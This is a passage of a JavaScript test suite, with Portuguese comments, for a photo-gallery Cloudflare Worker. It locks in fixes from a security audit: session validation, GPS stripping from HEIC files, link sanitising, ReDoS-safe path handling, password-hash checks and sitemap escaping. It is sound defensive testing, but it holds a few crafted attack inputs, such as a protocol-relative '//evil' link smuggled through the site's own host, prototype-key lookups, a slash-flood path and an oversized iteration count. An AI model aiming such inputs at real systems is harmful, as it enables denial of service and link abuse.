// checagem de inatividade era pulada em silêncio — a sessão degradava para
// "sem checagem de inatividade" em vez de ser recusada. Estes testes afirmam
// que qualquer campo fora da forma esperada derruba o registro inteiro.
describe('forma de admin_session: registro inesperado é recusado, não degradado', () => {
  const TOKEN = 'c'.repeat(64);

  function kv(sessoes = {}) {
    const store = new Map(Object.entries(sessoes));
    return { async get(k) { return store.has(k) ? store.get(k) : null; },
      async put(k, v) { store.set(k, v); }, async delete(k) { store.delete(k); },
      async list() { return { keys: [], list_complete: true }; }, _store: store };
  }
  const req = () => new Request('https://fotos.lucafchala.com/dashboard', {
    headers: { Cookie: `__Host-session=${TOKEN}`, 'User-Agent': 'ua-de-teste' },
  });

  it.each([
    ['lastSeen como string', JSON.stringify({ createdAt: Date.now(), lastSeen: 'ontem' })],
    ['lastSeen como objeto', JSON.stringify({ createdAt: Date.now(), lastSeen: {} })],
    ['fp como número', JSON.stringify({ createdAt: Date.now(), fp: 123 })],
    ['registro é um array', JSON.stringify([Date.now()])],
    ['registro é uma string', JSON.stringify('valida')],
  ])('recusa em vez de degradar: %s', async (_nome, raw) => {
    const store = kv({ [`admin_session:${TOKEN}`]: raw });
    expect(await verifySession({ FOTOS: store }, req())).toBe(false);
    // Recusar apaga o registro corrompido, no mesmo padrão dos outros ramos de
    // rejeição desta função — não deixa uma credencial ilegível no KV.
    expect(store._store.has(`admin_session:${TOKEN}`)).toBe(false);
  });

  it('aceita um registro de forma válida sem lastSeen/fp (sessão recém-criada antes da 1ª renovação)', async () => {
    const store = kv({ [`admin_session:${TOKEN}`]: JSON.stringify({ createdAt: Date.now() }) });
    expect(await verifySession({ FOTOS: store }, req())).toBe(true);
  });
});

describe('anexo de remoção: o portão é a capacidade de limpar', () => {
  function kv() {
    const store = new Map([['events', JSON.stringify([{
      id: 'e1', slug: 'evento', title: 'Evento', accessType: 'public',
      driveUrl: 'https://drive.google.com/x', visible: true, comingSoon: false,
      photos: [], thumbnailUrl: '', photosAlert: { active: false, addedAt: null, expiresAfterHours: 24 },
    }])]]);
    return { async get(k) { return store.has(k) ? store.get(k) : null; }, async put(k, v) { store.set(k, v); },
      async delete(k) { store.delete(k); }, async list() { return { keys: [], list_complete: true }; }, _store: store };
  }
  // O e-mail sai por `waitUntil`, fora do caminho da resposta: guardar as
  // promessas é o que permite ao teste olhar o anexo depois (mesmo padrão do
  // teste de contador — não aguardar mediria o nada).
  /** @type {Promise<unknown>[]} */
  let pendentes = [];
  // O carimbo dos e-mails espera a janela de 1 s do KV (tests/helpers/pedidos.js).
  beforeEach(() => { pendentes = []; relogioAdiantavel(); });
  afterEach(() => { vi.restoreAllMocks(); });
  const post = body => worker.fetch(new Request('https://fotos.lucafchala.com/api/removal-request', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json', 'Sec-Fetch-Site': 'same-origin', 'CF-Connecting-IP': '7.7.7.7' },
    body: JSON.stringify(body),
  }), {
    FOTOS: kv(), TURNSTILE_SECRET_KEY: 'ts',
    // Sem estes dois o e-mail nem é tentado, e o teste do anexo mediria o nada.
    RESEND_API_KEY: 're_teste', ADMIN_EMAIL: 'admin@exemplo.com',
  }, { waitUntil: p => { if (p && typeof p.then === 'function') pendentes.push(p); } });

  // HEIC é o padrão do iPhone e passava por isLikelyImage(), mas
  // stripImageMetadata() não sabia limpá-lo. A foto de quem PEDE REMOÇÃO saía
  // por e-mail com o GPS intacto, enquanto a política publicada afirmava sem
  // ressalva que os metadados são apagados. Hoje o strip entende ISO-BMFF, e
  // este teste guarda o que importa: o que sai no anexo.
  it('emails a HEIC only after the GPS is gone from the attachment', async () => {
    const enviados = [];
    globalThis.fetch = async (url, init) => {
      enviados.push({ url: String(url), body: init?.body });
      return new Response(JSON.stringify({ success: true, id: 'x' }), { status: 200 });
    };
    // HEIC de verdade em miniatura: ftyp + meta(iinf/iloc) + mdat, com o EXIF
    // endereçado por deslocamento absoluto — como o iPhone escreve.
    const heic = heicComExif('GPSLatitude:-23.5505');

    const res = await post({
      eventSlug: 'evento', method: 'upload', fileName: 'foto.heic',
      fileBase64: base64FromBytes(heic),
      email: 'titular@exemplo.com', phone: '11999999999', consent: true, turnstileToken: 'ok',
    });
    expect(res.status, await res.clone().text()).toBe(200);
    await Promise.all(pendentes);

    // Host por `new URL().host`, não por substring: `includes('api.resend.com')`
    // casaria também com `api.resend.com.exemplo.com`. É a mesma regra dos
    // outros dublês de e-mail desta suíte e a família de bug desta base
    // (.claude/rules/dados.md) — o CodeQL acusa como
    // js/incomplete-url-substring-sanitization mesmo dentro de teste.
    const email = enviados.find(e => new URL(e.url).host === 'api.resend.com');
    expect(email, 'o pedido tem de virar e-mail').toBeTruthy();
    const anexo = JSON.parse(email.body).attachments[0];
    const bytes = bytesFromBase64(anexo.content);
    expect(new TextDecoder('latin1').decode(bytes)).not.toContain('GPSLatitude');
    // …e o anexo continua sendo o arquivo do titular, não um pedaço dele.
    expect(bytes.length).toBe(heic.length);
  });

  it('refuses a HEIC it cannot parse, with advice that leads somewhere', async () => {
    globalThis.fetch = async () => new Response(JSON.stringify({ success: true }), { status: 200 });
    // ftyp + marca heic e mais nada: passa por isLikelyImage, mas não tem
    // sequer a caixa `meta` — o parser aborta em vez de chutar.
    const heic = new Uint8Array(64);
    heic.set([0x00, 0x00, 0x00, 0x20], 0);
    for (const [i, c] of [...'ftypheic'].entries()) heic[4 + i] = c.charCodeAt(0);

    const res = await post({
      eventSlug: 'evento', method: 'upload', fileName: 'foto.heic',
      fileBase64: base64FromBytes(heic),
      email: 'a@b.c', phone: '11999999999', consent: true, turnstileToken: 'ok',
    });
    const corpo = await res.json();
    expect(res.status, JSON.stringify(corpo)).toBe(415);
    // A recusa tem de ensinar a saída, não só dizer não.
    expect(corpo.error).toMatch(/HEIC/);
    expect(corpo.error).toMatch(/salve\/exporte de novo|número\/link/);
  });

  // O invariante que substitui as duas listas: o que não foi limpo não é
  // enviado, qualquer que seja o formato. Ensinar um formato novo ao strip é o
  // que abre o portão — não há segunda lista para lembrar de atualizar.
  it('never attaches a file that stripImageMetadata could not clean', () => {
    for (const bytes of [
      new Uint8Array([0x47, 0x49, 0x46, 0x38, 0x39, 0x61, 1, 1, 1, 1, 1, 1]), // GIF89a truncado
      new Uint8Array(Array(16).fill(0)),                                       // lixo
    ]) {
      expect(stripImageMetadata(base64FromBytes(bytes)).stripped,
        'arquivo que o parser não entende não pode reportar stripped:true').toBe(false);
    }
  });
});

describe('HEAD não conta visita nem custa escrita', () => {
  function kv() {
    const store = new Map([['events', JSON.stringify([{
      id: 'e1', slug: 'evento', title: 'Evento', accessType: 'public',
      driveUrl: 'https://drive.google.com/x', visible: true, comingSoon: false,
      photos: [], thumbnailUrl: '', photosAlert: { active: false, addedAt: null, expiresAfterHours: 24 },
    }])]]);
    const escritas = [];
    return { async get(k) { return store.has(k) ? store.get(k) : null; },
      async put(k, v) { escritas.push(k); store.set(k, v); },
      async delete(k) { store.delete(k); },
      async list() { return { keys: [], list_complete: true }; }, _escritas: escritas };
  }
  // waitUntil precisa ser AGUARDADO: o contador roda fora do caminho da
  // resposta, e um teste que não espera pelas promessas mediria o nada.
  const bater = async (method) => {
    const FOTOS = kv();
    const pendentes = [];
    const env = withDurableObjects({ FOTOS });
    const ctx = { waitUntil: p => pendentes.push(p) };

    // getEvents() guarda `events` num cache de MÓDULO com TTL. Entre testes do
    // mesmo arquivo isso vaza: sem forçar uma releitura, este teste enxerga a
    // lista de outro describe e o evento não existe (404). /api/healthz é o
    // único caminho que chama getEvents(env, true), então serve de primer.
    await worker.fetch(new Request('https://fotos.lucafchala.com/api/healthz'), env, ctx);
    FOTOS._escritas.length = 0;

    const res = await worker.fetch(
      new Request('https://fotos.lucafchala.com/evento', { method }), env, ctx);
    await Promise.all(pendentes);
    return { status: res.status, escritas: FOTOS._escritas, res, env };
  };

  // O HEAD é resolvido reexecutando a rota como GET, então sem exceção
  // explícita todo HEAD sem cookie contava uma visita — e HEAD é o método que
  // monitor de uptime e verificador de link usam. Continua sendo correção de
  // MÉTRICA, não de cota: robô não é visitante, em nenhum plano.
  it('conta a visita no GET e nunca no HEAD', async () => {
    const get = await bater('GET');
    expect(get.status).toBe(200);
    expect(await readCounter(get.env, 'views:evento'), 'GET conta').toBe(1);

    const head = await bater('HEAD');
    expect(head.status, 'HEAD continua respondendo como GET').toBe(200);
    expect(head.escritas, 'HEAD não pode gravar NADA em KV').toEqual([]);
    // O objeto dos contadores nem endereçado diz mais do que "não gravou": não
    // houve nem leitura. (Desde a v3.11.0 o /api/healthz do primer lê a
    // instância `degradacoes`, que é outro objeto e não conta visita nenhuma.)
    expect(head.env.COUNTER._instances.has('contadores'), 'HEAD não pode nem endereçar o contador').toBe(false);
    expect([...head.env.COUNTER._instances.keys()].every(n => n === 'degradacoes')).toBe(true);
  });

  // Se o HEAD emitisse o cookie de "já contado", o GET seguinte — o de verdade
  // — deixaria de contar. O monitor apagaria a visita do humano.
  it('does not send the already-counted cookie on HEAD', async () => {
    const head = await bater('HEAD');
    const cookies = head.res.headers.get('Set-Cookie') || '';
    expect(cookies).not.toMatch(/fv_evento=1/);
  });
});

describe('teto de pedidos de remoção é teto', () => {
  const fazer = (n, resolved) => Array.from({ length: n }, (_, i) => ({
    id: `r${i}`, resolved, createdAt: new Date(2020, 0, 1 + i).toISOString(),
  }));

  // O teto só aparava os RESOLVIDOS, então não valia quando os não-resolvidos
  // sozinhos já o ultrapassavam, e um backup grande passava inteiro.
  it('caps even when every record is unresolved', () => {
    const lista = fazer(700, false);
    trimRequests(lista, 500);
    expect(lista).toHaveLength(500);
  });

  it('keeps the newest when it has to cut unresolved ones', () => {
    const lista = fazer(600, false);
    trimRequests(lista, 500);
    // fazer() gera do mais antigo para o mais novo; sobreviver = ser recente.
    expect(lista.some(r => r.id === 'r599'), 'o mais novo sobrevive').toBe(true);
    expect(lista.some(r => r.id === 'r0'), 'o mais antigo cai').toBe(false);
  });

  it('still prioritises unresolved over resolved', () => {
    const lista = [...fazer(300, true), ...fazer(300, false)];
    trimRequests(lista, 400);
    expect(lista).toHaveLength(400);
    expect(lista.filter(r => !r.resolved), 'nenhum pedido em aberto foi descartado').toHaveLength(300);
  });

  it('leaves a list under the cap untouched', () => {
    const lista = fazer(10, false);
    const antes = lista.map(r => r.id);
    trimRequests(lista, 500);
    expect(lista.map(r => r.id)).toEqual(antes);
  });
});

describe('markdown: URL protocol-relative não é caminho interno', () => {
  // `//exemplo.com/x` começa com `/` e era devolvida crua como se fosse um
  // caminho do site, pulando a validação de esquema e host — e sem
  // rel="noopener", porque isExternal() testa ^https:// e `//` não casa.
  it('does not treat //host/path as an internal path', () => {
    expect(resolveDocHref('//exemplo.com/x')).toBeNull();
    expect(resolveDocHref('//exemplo.com')).toBeNull();
  });

  it('keeps real internal paths working', () => {
    expect(resolveDocHref('/privacidade')).toBe('/privacidade');
    expect(resolveDocHref('/legal/registro-de-operacoes')).toBe('/legal/registro-de-operacoes');
  });

  it('renders a protocol-relative target as plain text, with no anchor', () => {
    const { html } = renderMarkdown('veja [isto](//exemplo.com/x)');
    expect(html).not.toContain('<a ');
    expect(html).not.toContain('//exemplo.com');
    expect(html).toContain('isto');
  });

  // A guarda acima ficava para trás no caminho de "mesmo host": um link
  // absoluto para o nosso domínio com barra dupla no caminho volta como
  // `url.pathname`, e `new URL('https://fotos.lucafchala.com//evil/x').pathname`
  // é "//evil/x" — o mesmo href protocol-relative, reintroduzido pela porta dos
  // fundos, que o browser resolve como https://evil/x. Duas checagens da mesma
  // regra, e a segunda não sabia da primeira.
  it('não deixa o caminho do próprio host virar URL protocol-relative', () => {
    expect(resolveDocHref('https://fotos.lucafchala.com//exemplo.com/x')).toBe('/exemplo.com/x');
    expect(resolveDocHref('https://fotos.lucafchala.com////exemplo.com')).toBe('/exemplo.com');
    // O caminho normal do mesmo host continua intacto.
    expect(resolveDocHref('https://fotos.lucafchala.com/privacidade')).toBe('/privacidade');
    expect(resolveDocHref('https://fotos.lucafchala.com/')).toBe('/');
  });

  // Indexar o mapa sem Object.hasOwn achava os membros do Object.prototype: um
  // link para `constructor` era truthy e virava
  // "/legal/function Object() { [native code] }". É o mesmo cuidado que o
  // `?tema=` do /suporte já tomava em index.js — faltava aqui.
  it('não resolve chave herdada do Object.prototype como documento', () => {
    for (const chave of ['constructor', 'toString', '__proto__', 'hasOwnProperty', 'valueOf']) {
      expect(resolveDocHref(chave), chave).toBeNull();
    }
    // E um documento de verdade continua resolvendo.
    expect(resolveDocHref('ROPA.md')).toBe('/legal/registro-de-operacoes');
  });
});

// O campo de nome do portão do Drive alimenta `consenter_name`, que é a peça de
// não-repúdio do registro de consentimento. Marcar o aceite DISPARA o pedido na
// hora ("no click needed"), e o nome é lido naquele instante — então a ordem dos
// elementos na tela decide se o que a pessoa digitou chega ou não ao banco.
describe('portão do Drive: o campo de nome vem antes do aceite', () => {
  const EV = {
    id: '1', slug: 'alemanha', title: 'Alemanha', accessType: 'public',
    driveUrl: 'https://drive.google.com/drive/folders/x', photos: [],
  };

  it('o nome aparece ANTES da caixa de aceite na marcação', () => {
    const html = eventHTML(EV, 2026, null, 'n', 'dn', 'ft');
    const nome = html.indexOf('id="drive-name-toggle"');
    const aceite = html.indexOf('id="drive-consent"');
    expect(nome).toBeGreaterThan(-1);
    expect(aceite).toBeGreaterThan(-1);
    // Com o nome embaixo, quem lê de cima para baixo marca o aceite primeiro, o
    // pedido sai com o nome vazio, e o que for digitado depois é descartado em
    // silêncio — não existe um segundo pedido para levá-lo.
    expect(nome, 'o convite para incluir o nome tem de vir antes do aceite').toBeLessThan(aceite);
  });

  it('o campo é congelado quando o link fica pronto, em vez de aceitar texto sem efeito', () => {
    const html = eventHTML(EV, 2026, null, 'n', 'dn', 'ft');
    expect(html).toContain('function lockDriveName()');
    // No sucesso, e só no sucesso: no erro o Turnstile renova o token e tenta de
    // novo, e essa tentativa ainda pode levar um nome digitado no meio.
    const lockCall = html.indexOf('lockDriveName();');
    const readyState = html.indexOf("driveLinkState = 'ready';");
    const errorState = html.indexOf("driveLinkState = 'error';");
    expect(lockCall).toBeGreaterThan(readyState);
    expect(lockCall).toBeLessThan(errorState);
  });
});

// ---------------------------------------------------------------------------
// Achados da revisão de auditoria. Cada bloco abaixo prende um defeito REAL
// encontrado lendo o código, não um caso hipotético — e prende o comportamento
// pelo lado NEGATIVO ("isto tem que ser recusado"), porque todos eles falhavam
// em silêncio: nenhum quebrava uma tela, nenhum aparecia num teste funcional.
// ---------------------------------------------------------------------------
describe('auditoria: invariantes e entradas não confiáveis', () => {
  const TOKEN = 'a'.repeat(64);

  function kvComSessao(initial = {}) {
    const store = new Map(Object.entries({
      events: '[]',
      [`admin_session:${TOKEN}`]: JSON.stringify({ createdAt: Date.now() }),
      ...initial,
    }));
    return {
      async get(k) { return store.has(k) ? store.get(k) : null; },
      async put(k, v) { store.set(k, v); },
      async delete(k) { store.delete(k); },
      async list({ prefix = '' } = {}) {
        return { keys: [...store.keys()].filter(k => k.startsWith(prefix)).map(name => ({ name })), list_complete: true, cursor: null };
      },
      _store: store,
    };
  }
  const ctx = { waitUntil: () => {} };
  const admin = (url, method, body) => new Request(url, {
    method,
    headers: {
      'Content-Type': 'application/json',
      'Sec-Fetch-Site': 'same-origin',
      Cookie: `__Host-session=${TOKEN}`,
    },
    body: JSON.stringify(body),
  });

  // -------------------------------------------------------------------------
  // Vários destaques são permitidos — a galeria só reserva o layout "super
  // destaque" de largura cheia para quando existe exatamente um.
  // -------------------------------------------------------------------------
  it('criar um projeto destacado não desfaz o destaque anterior', async () => {
    const env = withDurableObjects({
      FOTOS: kvComSessao({
        events: JSON.stringify([{ id: 'velho', slug: 'velho', title: 'Velho', pinned: true, driveUrl: 'https://drive.google.com/a' }]),
      }),
    });
    const res = await worker.fetch(admin('https://fotos.lucafchala.com/api/events', 'POST', {
      slug: 'novo', title: 'Novo', driveUrl: 'https://drive.google.com/b', pinned: true,
    }), env, ctx);
    expect(res.status, await res.clone().text()).toBe(201);

    const events = JSON.parse(env.FOTOS._store.get('events'));
    expect(events.filter(e => e.pinned)).toHaveLength(2);
    expect(events.find(e => e.slug === 'novo').pinned).toBe(true);
    expect(events.find(e => e.slug === 'velho').pinned).toBe(true);
  });

  it('criar um projeto SEM destaque não mexe no destaque existente', async () => {
    const env = withDurableObjects({
      FOTOS: kvComSessao({
        events: JSON.stringify([{ id: 'velho', slug: 'velho', title: 'Velho', pinned: true, driveUrl: 'https://drive.google.com/a' }]),
      }),
    });
    const res = await worker.fetch(admin('https://fotos.lucafchala.com/api/events', 'POST', {
      slug: 'novo', title: 'Novo', driveUrl: 'https://drive.google.com/b',
    }), env, ctx);
    expect(res.status).toBe(201);
    const events = JSON.parse(env.FOTOS._store.get('events'));
    expect(events.find(e => e.slug === 'velho').pinned).toBe(true);
  });

  // -------------------------------------------------------------------------
  // `eventSlug` era o único campo do corpo público sem forma nem teto.
  // -------------------------------------------------------------------------
  it('recusa um pedido de remoção com eventSlug fora da gramática de slug', async () => {
    // Todos os outros campos levam `.slice()`; este ia cru para dentro do
    // valor gravado em `removal_requests`. Um slug de megabytes é uma forma
    // barata de estourar o teto de 25 MB por valor do KV — e a escrita que
    // falha derruba a LISTA INTEIRA de pedidos, não só o excedente.
    const env = withDurableObjects({
      FOTOS: kvComSessao(),
      TURNSTILE_SECRET_KEY: 'ts',
    });
    globalThis.fetch = async () => new Response(JSON.stringify({ success: true }), { status: 200 });
    const res = await worker.fetch(new Request('https://fotos.lucafchala.com/api/removal-request', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json', 'Sec-Fetch-Site': 'same-origin', 'CF-Connecting-IP': '9.9.9.9' },
      body: JSON.stringify({
        eventSlug: 'x'.repeat(5000),
        method: 'number', value: '42',
        email: 'a@b.co', phone: '11999999999',
        consent: true, turnstileToken: 'ok',
      }),
    }), env, ctx);
    expect(res.status).toBe(400);
    // E nada foi gravado — o ponto do controle é não deixar o valor crescer.
    expect(pedidosGravados(env.FOTOS._store)).toEqual([]);
  });

  // -------------------------------------------------------------------------
  // Restore é read-modify-write: tem de ler o KV de verdade.
  // -------------------------------------------------------------------------
  // Sem relógio: basta haver cópia no isolate e a leitura do KV falhar.
  it('com o KV sem ler, o restore não grava a cópia velha por cima', async () => {
    const FOTOS = kvComSessao({ events: JSON.stringify([{ id: 'velho', slug: 'velho', title: 'Velho', driveUrl: 'https://drive.google.com/a' }]) });
    const env = withDurableObjects({ FOTOS });
    await getEvents(env, true);
    const ler = FOTOS.get;
    FOTOS.get = async k => { if (k === 'events') throw new Error('KV fora'); return ler(k); };
    const gravadas = [];
    const gravar = FOTOS.put;
    FOTOS.put = async (k, v) => { gravadas.push(k); return gravar(k, v); };
    vi.spyOn(console, 'error').mockImplementation(() => {});
    const res = await worker.fetch(admin('https://fotos.lucafchala.com/api/backup/restore', 'POST', {
      events: [{ id: 'novo', slug: 'novo', title: 'Novo', driveUrl: 'https://drive.google.com/b' }],
    }), env, ctx);
    expect(res.status).toBeGreaterThanOrEqual(500);
    expect(gravadas).not.toContain('events');
    vi.restoreAllMocks();
  });

  it('o restore de backup lê o KV de verdade — nunca a cópia de sobrevivência', () => {
    // Por que importa: sem `fresh`, uma falha de LEITURA do KV cai para a
    // cópia de até sete dias, e o `saveEvents` seguinte grava essa cópia por
    // cima do estado atual — uma indisponibilidade temporária de leitura vira
    // perda de dados permanente. Era a única escrita de eventos do painel que
    // lia do cache.
    const restore = servidor.slice(servidor.indexOf('async function handleRestoreBackup'));
    const corpo = restore.slice(0, restore.indexOf('\n}\n'));
    expect(corpo).toContain('getEvents(env, true)');
    expect(corpo).not.toMatch(/getEvents\(env\)\s*;/);
  });

  // -------------------------------------------------------------------------
  // Credencial não mora no código.
  // -------------------------------------------------------------------------
  it('nenhum token de push do Uptime Kuma no código-fonte', () => {
    // O repositório é público — está linkado como "Código-fonte" no rodapé de
    // toda página. A URL de push do Kuma embute o token do monitor, que é a
    // credencial inteira: quem a tem mantém um monitor verde sobre um serviço
    // caído. Ela vem de `env.KUMA_PUSH_URL`.
    expect(servidor).not.toMatch(/api\/push\/[A-Za-z0-9]{6,}/);
    expect(servidor).toContain('env.KUMA_PUSH_URL');
  });

  it('normalizar o caminho não é quadrático no número de barras', async () => {
    // `pathname.replace(/\/+$/, '')` parece inocente e é O(n²): a cada posição
    // inicial o motor consome todas as barras e volta testando `$`. Num caminho
    // só de barras isso vira CPU de verdade — 16 mil barras medem ~110 ms,
    // contra o teto de 10 ms por requisição do plano gratuito. Como o caminho
    // vem da URL, derrubar uma invocação custaria uma requisição comprida.
    // CodeQL classifica como js/polynomial-redos (alta).
    expect(servidor).not.toMatch(/\.replace\(\s*\/\\\/\+\$\//);
    expect(servidor).toContain('stripTrailingSlashes');

    // E a normalização continua valendo: barra final não muda a rota.
    const e = { FOTOS: { async get() { return null; }, async put() {}, async delete() {}, async list() { return { keys: [], list_complete: true }; } } };
    const get = p => worker.fetch(new Request('https://fotos.lucafchala.com' + p), e, { waitUntil: () => {} });
    expect((await get('/sobre')).status).toBe(200);
    expect((await get('/sobre/')).status).toBe(200);
    expect((await get('/sobre///')).status).toBe(200);

    // Caminho patológico responde sem queimar CPU (a versão com regex levava
    // centenas de ms só para normalizar).
    const t0 = Date.now();
    expect((await get('/' + '/'.repeat(20000))).status).toBe(200); // vira '/'
    expect(Date.now() - t0).toBeLessThan(2000);
  });

  it('o heartbeat do Kuma não dispara uma subrequisição por requisição', () => {
    // Era `ctx.waitUntil(pushToKuma(env))` sem trava, ou seja, um fetch de
    // saída por visita — o plano gratuito dá 50 subrequisições por invocação, e
    // o resto do projeto conta cada uma. A trava de tempo é o que separa
    // "batimento regular" de "um push por página vista".
    expect(servidor).toContain('KUMA_MIN_INTERVAL_MS');
    expect(servidor).toMatch(/_kumaLastPush\s*<\s*KUMA_MIN_INTERVAL_MS/);
  });
});

// ---------------------------------------------------------------------------
describe('auditoria: credencial guardada ilegível não pode virar exceção', () => {
  // `verifyPassword` lê a contagem de iterações do PRÓPRIO registro guardado.
  // Um valor corrompido (restore torto, escrita truncada, edição à mão no KV)
  // fazia `deriveBits` lançar de dentro do login — 500 na tela em vez do
  // "senha incorreta" que o fluxo sabe tratar. O 500 esconde a causa do dono e
  // desvia do redirect que contabiliza a tentativa.
  it('recusa (sem lançar) um hash com contagem de iterações ilegível', async () => {
    await expect(verifyPassword('qualquer', 'pbkdf2:abc:00ff:deadbeef')).resolves.toBe(false);
  });

  it('recusa um hash com contagem de iterações absurda em vez de queimar CPU', async () => {
    // O outro lado do portão: a contagem vem do registro, e um número enorme é
    // uma forma barata de estourar o orçamento de CPU do Worker a cada
    // tentativa — negação de serviço sobre o único caminho de entrada do
    // painel. Tem de ser recusado DEPRESSA, não computado.
    const t0 = Date.now();
    await expect(verifyPassword('qualquer', `pbkdf2:99999999999:00ff:deadbeef`)).resolves.toBe(false);
    expect(Date.now() - t0).toBeLessThan(1000);
  });

  it('recusa um hash cujo salt não é hexadecimal', async () => {
    await expect(verifyPassword('qualquer', 'pbkdf2:100000:zzzz:deadbeef')).resolves.toBe(false);
  });

  it('continua aceitando a senha certa de um hash íntegro', async () => {
    // O contrapeso: os portões acima não podem ter fechado o caminho normal.
    const stored = await hashPassword('uma-senha-longa-o-suficiente-123');
    await expect(verifyPassword('uma-senha-longa-o-suficiente-123', stored)).resolves.toBe(true);
    await expect(verifyPassword('outra-senha-qualquer-longa-456', stored)).resolves.toBe(false);
  });
});

// ---------------------------------------------------------------------------
describe('auditoria: sitemap é XML, e XML quebra com & solto', () => {
  function kv(events) {
    const store = new Map(Object.entries({ events: JSON.stringify(events) }));
    return { async get(k) { return store.has(k) ? store.get(k) : null; },
      async put(k, v) { store.set(k, v); }, async delete(k) { store.delete(k); },
      async list() { return { keys: [], list_complete: true }; }, _store: store };
  }
  const ctx = { waitUntil: () => {} };

  it('escapa o lastmod, não só o slug', async () => {
    // `lastmod` sai de updatedAt/date/createdAt, que um restore de backup
    // mescla verbatim. Um `&` solto basta para tornar o documento malformado —
    // e um sitemap malformado é descartado INTEIRO pelo Google, não na linha.
    // O slug já era escapado; ter escapado só um dos dois era o acidente.
    //
    // Isolate FRIO: `handleSitemap` lê por `getEvents(env)` sem `fresh`, então
    // o cache de módulo de um teste anterior responderia no lugar deste KV.
    // É o mesmo motivo de `coldIsolate()` em kv.test.js.
    vi.resetModules();
    const { default: coldWorker } = await import('../src/index.js');
    const env = withDurableObjects({
      FOTOS: kv([{ id: 'a', slug: 'evento', title: 'E', visible: true, updatedAt: '2026&<x>01' }]),
    });
    const res = await coldWorker.fetch(new Request('https://fotos.lucafchala.com/sitemap.xml'), env, ctx);
    const xml = await res.text();
    expect(xml).toContain('<lastmod>2026&amp;&lt;x&gt;01</lastmod>');
    // Nenhum `&` cru sobrou fora de uma entidade — que é a condição de o
    // documento ser XML válido.
    expect(xml).not.toMatch(/&(?!amp;|lt;|gt;|quot;|#x27;)/);
  });

  it('exclui eventos accessType private/family — sitemap não anuncia o slug a crawlers (F1, avaliação externa)', async () => {
    // Achado F1 da avaliação de 2026-09: o sitemap público era o jeito mais
    // barato de um crawler achar o slug de um álbum "família"/"privado" sem
    // nem visitar a galeria. O gate de auto-declaração continua existindo
    // (ver drive-gate.test.js) — sumir do sitemap reduz o alcance de busca,
    // não substitui o gate nem promete confidencialidade.
    vi.resetModules();
    const { default: coldWorker } = await import('../src/index.js');
    const env = withDurableObjects({
      FOTOS: kv([
        { id: 'a', slug: 'publico', title: 'P', visible: true, accessType: 'public' },
        { id: 'b', slug: 'da-familia', title: 'F', visible: true, accessType: 'family' },
        { id: 'c', slug: 'so-participantes', title: 'Pr', visible: true, accessType: 'private' },
      ]),
    });
    const res = await coldWorker.fetch(new Request('https://fotos.lucafchala.com/sitemap.xml'), env, ctx);
    const xml = await res.text();
    expect(xml).toContain('<loc>https://fotos.lucafchala.com/publico</loc>');
    expect(xml).not.toContain('da-familia');
    expect(xml).not.toContain('so-participantes');
  });
});

// ---------------------------------------------------------------------------
describe('auditoria: página de evento restrito sai da indexação de busca (F1, avaliação externa)', () => {
  function kv(events) {
    const store = new Map(Object.entries({ events: JSON.stringify(events) }));
    return { async get(k) { return store.has(k) ? store.get(k) : null; },
      async put(k, v) { store.set(k, v); }, async delete(k) { store.delete(k); },
      async list() { return { keys: [], list_complete: true }; }, _store: store };
  }
  const ctx = { waitUntil: () => {} };

  it('manda X-Robots-Tag: noindex em accessType family/private, mas não em public', async () => {
    // Complementa a exclusão do sitemap acima: o header sobrevive mesmo se o
    // slug vazar por outro caminho (link compartilhado, backlink) que não o
    // sitemap.xml.
    vi.resetModules();
    const { default: coldWorker } = await import('../src/index.js');
    const env = withDurableObjects({
      FOTOS: kv([
        { id: 'a', slug: 'publico', title: 'P', visible: true, accessType: 'public', driveUrl: 'https://drive.google.com/x' },
        { id: 'b', slug: 'da-familia', title: 'F', visible: true, accessType: 'family', driveUrl: 'https://drive.google.com/x' },
        { id: 'c', slug: 'so-participantes', title: 'Pr', visible: true, accessType: 'private', driveUrl: 'https://drive.google.com/x' },
      ]),
    });
    const pub = await coldWorker.fetch(new Request('https://fotos.lucafchala.com/publico'), env, ctx);
    expect(pub.headers.get('X-Robots-Tag')).toBeNull();
    const fam = await coldWorker.fetch(new Request('https://fotos.lucafchala.com/da-familia'), env, ctx);
    expect(fam.headers.get('X-Robots-Tag')).toMatch(/noindex/);
    const priv = await coldWorker.fetch(new Request('https://fotos.lucafchala.com/so-participantes'), env, ctx);
    expect(priv.headers.get('X-Robots-Tag')).toMatch(/noindex/);
  });
});

describe('"Em breve": fora do sitemap e com noindex até publicar', () => {
  const kv = (/** @type {any[]} */ events) => {
    const store = new Map(Object.entries({ events: JSON.stringify(events) }));
    return { async get(/** @type {string} */ k) { return store.has(k) ? store.get(k) : null; },
      async put() {}, async delete() {}, async list() { return { keys: [], list_complete: true }; } };
  };
  const ctx = { waitUntil: () => {} };

  it('a página manda noindex e o sitemap não a lista; publicada, volta a ser indexável', async () => {
    const mk = (/** @type {boolean} */ comingSoon) => withDurableObjects({
      FOTOS: kv([{ id: 'a', slug: 'breve', title: 'B', visible: true, comingSoon, accessType: 'public', driveUrl: 'https://drive.google.com/x' }]),
    });
    vi.resetModules();
    const { default: w } = await import('../src/index.js');
    const emBreve = mk(true);
    expect((await w.fetch(new Request('https://fotos.lucafchala.com/breve'), emBreve, ctx)).headers.get('X-Robots-Tag')).toMatch(/noindex/);
    expect(await (await w.fetch(new Request('https://fotos.lucafchala.com/sitemap.xml'), emBreve, ctx)).text()).not.toContain('/breve<');
    vi.resetModules();
    const { default: w2 } = await import('../src/index.js');
    const publicado = mk(false);
    expect((await w2.fetch(new Request('https://fotos.lucafchala.com/breve'), publicado, ctx)).headers.get('X-Robots-Tag')).toBeNull();
    expect(await (await w2.fetch(new Request('https://fotos.lucafchala.com/sitemap.xml'), publicado, ctx)).text()).toContain('/breve</loc>');
  });
});

// ---------------------------------------------------------------------------
describe('export de CSV do navegador: mesma defesa do servidor', () => {
  // O `csvCell()` do servidor (testado lá em cima) neutraliza injeção de
  // fórmula, mas quem baixa "solicitações de remoção" e "métricas" no painel
  // passa pelo `toCSV()` que vive DENTRO do template literal do painel —
  // fora do alcance do lint, do tsc e de qualquer import. Ele fazia só a
  // citação de CSV enquanto o comentário dizia "matches server", e é justamente
  // o export do navegador que carrega `message` e `value`: texto cru do
  // visitante, aberto pelo dono numa planilha com dados pessoais na tela.
  //
  // O teste EXTRAI a função do template e a executa, em vez de procurar uma
  // string na fonte: uma guarda que casa com o texto mas não com o
  // comportamento é a guarda que continua passando depois de alguém quebrá-la.
  const dashboardSource = fonteDoPainel();

  function browserToCSV() {
